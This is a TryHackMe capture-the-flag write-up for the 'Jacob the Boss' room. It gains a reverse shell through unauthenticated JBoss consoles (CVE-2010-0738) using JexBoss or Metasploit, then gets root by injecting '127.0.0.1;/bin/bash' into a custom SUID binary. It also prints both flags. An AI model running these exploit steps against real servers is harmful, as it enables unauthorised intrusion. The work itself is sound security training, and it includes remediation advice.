---
tags:
  - CTF
  - TryHackMe
  - writeup
  - centos
  - command-injection
  - cve-2010-0738
  - java
  - jboss
  - linux
  - privesc
  - rce
  - suid
  - java-deserialization
  - suid-command-injection
difficulty: Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
---

# Jacob the Boss — TryHackMe

## Room Info
- **Platform:** TryHackMe
- **Difficulty:** Medium
- **Category:** JBoss / Java Deserialization / SUID Command Injection
- **Link:** https://tryhackme.com/r/room/jacobtheboss
- **Hosts Entry:** `jacobtheboss.box`

---

## Summary

CentOS box with a wide attack surface (20+ open ports) but the intended path is through an unauthenticated JBoss Application Server on port 8080. The JMX console, web console, and JMXInvokerServlet are all accessible without credentials, enabling RCE via JexBoss or Metasploit's `jboss_deploymentfilerepository` module. Initial shell lands as `jacob`. Privilege escalation abuses a custom SUID binary called `pingsys` that passes user input directly to `system()`, allowing command injection to spawn a root shell.

---

## Flags

| Question | Answer |
|----------|--------|
| user.txt | `f4d491f280de360cc49e26ca1587cbcc` |
| root.txt | `29a5641eaa0c01abe5749608c8232806` |

---

## Enumeration

### Hosts File

```bash
echo "<TARGET_IP> jacobtheboss.box" | sudo tee -a /etc/hosts
```

### Port Scan

```bash
nmap -sC -sV -p- <TARGET_IP>
```

```
22/tcp    open  ssh          OpenSSH 7.4 (CentOS)
80/tcp    open  http         Apache httpd 2.4.6 (CentOS) PHP/7.3.20
111/tcp   open  rpcbind
1090/tcp  open  java-rmi     Java RMI
1098/tcp  open  java-rmi     Java RMI
1099/tcp  open  java-rmi     Java RMI Registry
3306/tcp  open  mysql        MariaDB
3873/tcp  open  java-rmi
4444/tcp  open  krb524
4445/tcp  open  upnotifyp
4446/tcp  open  n1-fwp
4457/tcp  open  prRegister
4712/tcp  open  unknown
4713/tcp  open  pulseaudio
8009/tcp  open  ajp13        Apache Jserv
8080/tcp  open  http         Apache Tomcat/Coyote JSP engine (JBoss)
8083/tcp  open  http         JBoss service
```

Plus several high-numbered ephemeral ports. The key services are port 80 (blog), 8080 (JBoss), and 3306 (MySQL).

### Port 80 -- Dotclear Blog

Apache serving a Dotclear-powered blog. One post visible, authored by `jacob`. Login page at `/admin/auth.php`.

### Port 8080 -- JBoss Application Server

Standard JBoss landing page. The JMX console and web console are accessible **without authentication**.

### Nmap Vuln Script

```bash
nmap --script vuln -p 8080 jacobtheboss.box
```

Flags CVE-2010-0738 (JBoss unauthenticated access to JMX console).

---

## Exploitation -- JBoss RCE

### Option A: JexBoss (Preferred)

[JexBoss](https://github.com/joaomatosf/jexboss) is a dedicated JBoss exploitation tool:

```bash
git clone https://github.com/joaomatosf/jexboss.git
cd jexboss
python jexboss.py -host http://jacobtheboss.box:8080
```

Output identifies multiple vulnerable endpoints:

```
[*] Checking admin-console:             [ OK ]
[*] Checking Struts2:                   [ OK ]
[*] Checking Servlet Deserialization:   [ OK ]
[*] Checking Application Deserialization: [ OK ]
[*] Checking Jenkins:                   [ OK ]
[*] Checking web-console:              [ VULNERABLE ]
[*] Checking jmx-console:             [ VULNERABLE ]
[*] Checking JMXInvokerServlet:        [ VULNERABLE ]
```

Accept the exploitation prompt, start a listener, and provide your attacker IP/port:

```bash
# Listener
nc -lnvp 4444
```

JexBoss sends the exploit and catches a reverse shell as `jacob`.

### Option B: Metasploit

```
use exploit/multi/http/jboss_deploymentfilerepository
set RHOSTS jacobtheboss.box
set RPORT 8080
set LHOST <ATTACKER_IP>
run
```

Opens a Meterpreter session. Type `shell` for an interactive shell.

### User Flag

```bash
cat /home/jacob/user.txt
# f4d491f280de360cc49e26ca1587cbcc
```

---

## Privilege Escalation -- SUID pingsys Binary

### SUID Discovery

```bash
find / -user root -perm -u=s 2>/dev/null
```

Among the standard SUID binaries, one stands out:

```
/usr/bin/pingsys
```

This is **not** a standard Linux binary. It's a custom program.

### Analysis

`pingsys` is a SUID root binary that takes an IP address as input and passes it to `system()` for a ping command. Since `system()` invokes a shell, the input is vulnerable to command injection via semicolons or other shell metacharacters.

### Exploitation

```bash
/usr/bin/pingsys "127.0.0.1;/bin/bash"
```

```
PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.

root@jacobtheboss:~# id
uid=0(root) gid=0(root) groups=0(root),1001(jacob)
```

> [!note] Why This Works
> The binary is SUID root and calls `system()` with unsanitized input. The semicolon terminates the ping command and `/bin/bash` executes as root. This is the textbook example of why `system()` should never be used in SUID programs. Use `execve()` with explicit argument arrays instead.

### Root Flag

```bash
cat /root/root.txt
# 29a5641eaa0c01abe5749608c8232806
```

---

## Dead Ends

| Approach | Why It Failed |
|----------|---------------|
| Dotclear admin login brute-force (`/admin/auth.php`) | No valid credentials found, not the intended path |
| MySQL (port 3306) remote access | Access denied for remote connections |
| Java RMI enumeration (1090/1098/1099) | Interesting but not needed; JBoss web exploitation is faster |
| Port 80 gobuster enumeration | Nothing useful beyond the admin login page |
| Standard SUID binaries (pkexec, etc.) | Patched versions, not exploitable |
| Kernel exploits | Not needed; `pingsys` is the intended vector |

---

## Bad Habits This Room Catches

> [!danger] **`find / -perm -u=s 2>/dev/null` — Spot Non-Standard SUID Binaries**
> `/usr/bin/pingsys` is a custom SUID binary with trivial command injection. In a list of 15+ standard SUID binaries (`passwd`, `ping`, `sudo`), beginners often scan the list and move on because nothing looks "exploitable." Train your eye to spot the one that doesn't belong. If you don't recognize a SUID binary name, it's almost certainly the intended privesc.

> [!danger] **Prioritize Known-Vulnerable Application Servers Over Generic Web Content**
> With 20+ open ports, the instinct is to enumerate everything. But port 8080 (JBoss) with unauthenticated management consoles is an instant RCE. Run `nmap --script vuln` on Java service ports before spending time on the blog, MySQL, or RPC services. JBoss, Tomcat, and JMX are high-value targets.

---

## Don't Walk Into This

> [!warning] **Getting Overwhelmed by 20+ Open Ports**
> The box has a massive port surface: SSH, HTTP, MySQL, multiple Java RMI ports, JBoss, AJP, and more. The instinct is to enumerate every single one. The room name ("Jacob the Boss" → J-Boss → JBoss) literally tells you where to look. When the room title is a hint, use it. Prioritize web management consoles on common Java ports (8080, 8443, 9990) first.

> [!warning] **Brute-Forcing the Dotclear Blog Admin Instead of Checking JBoss**
> Port 80 has a Dotclear blog with an admin login page. The instinct is "blog admin = brute force." But JBoss on 8080 requires *zero* credentials — the JMX console is wide open. Don't spend time cracking logins on one service when another service has no authentication at all.

---

## Key Lessons

> [!tip] JBoss Unauthenticated Consoles
> JBoss deployments with exposed JMX or web consoles without authentication are an instant RCE. JexBoss automates detection and exploitation. Always check `/jmx-console`, `/web-console`, and `/invoker/JMXInvokerServlet` on Java app servers.

> [!tip] Custom SUID Binaries Over Standard Ones
> When running `find / -perm -u=s`, train your eye to spot non-standard binaries. Standard ones like `passwd`, `ping`, `sudo` are expected. Anything custom (like `pingsys`) is almost certainly the intended privesc vector.

> [!warning] system() in SUID Programs
> Any SUID binary that uses C's `system()` function with user-controlled input is trivially exploitable via command injection. The fix is `execve()` with a fixed argument array, or dropping privileges before calling `system()`.

> [!tip] Don't Get Overwhelmed by Port Count
> 20+ open ports can be intimidating. Prioritize web services and known-vulnerable application servers. The room name ("Jacob the Boss" -> JBoss) is a direct hint at the attack vector.

> [!note] CVE-2010-0738
> An old but common finding in real-world pentests. JBoss AS 4.x and 5.x shipped with unauthenticated management consoles by default. Many legacy deployments in enterprise environments still have this misconfiguration.

---


---

## Lessons Learned

**Rabbit holes are part of the process** — documenting what didn't work is as valuable as what did.

**Known CVE exploitation** — CVE-2010-0738 demonstrates the importance of patching known vulnerabilities promptly.

**Privilege escalation** — always enumerate SUID binaries, sudo permissions, and cron jobs systematically.

## Tools Used

- `nmap` (including `--script vuln`)
- [JexBoss](https://github.com/joaomatosf/jexboss) (JBoss exploitation framework)
- Metasploit `jboss_deploymentfilerepository` (alternative)
- `nc` / `rlwrap` (reverse shell listener)
- LinPEAS / LinEnum (SUID binary discovery)
- `find` (manual SUID search)

---

## Tags

#ctf #thm #tryhackme #jboss #java #rce #suid #command-injection #privesc #linux #centos #cve-2010-0738

---

*TryHackMe — Jacob the Boss | Pwned*
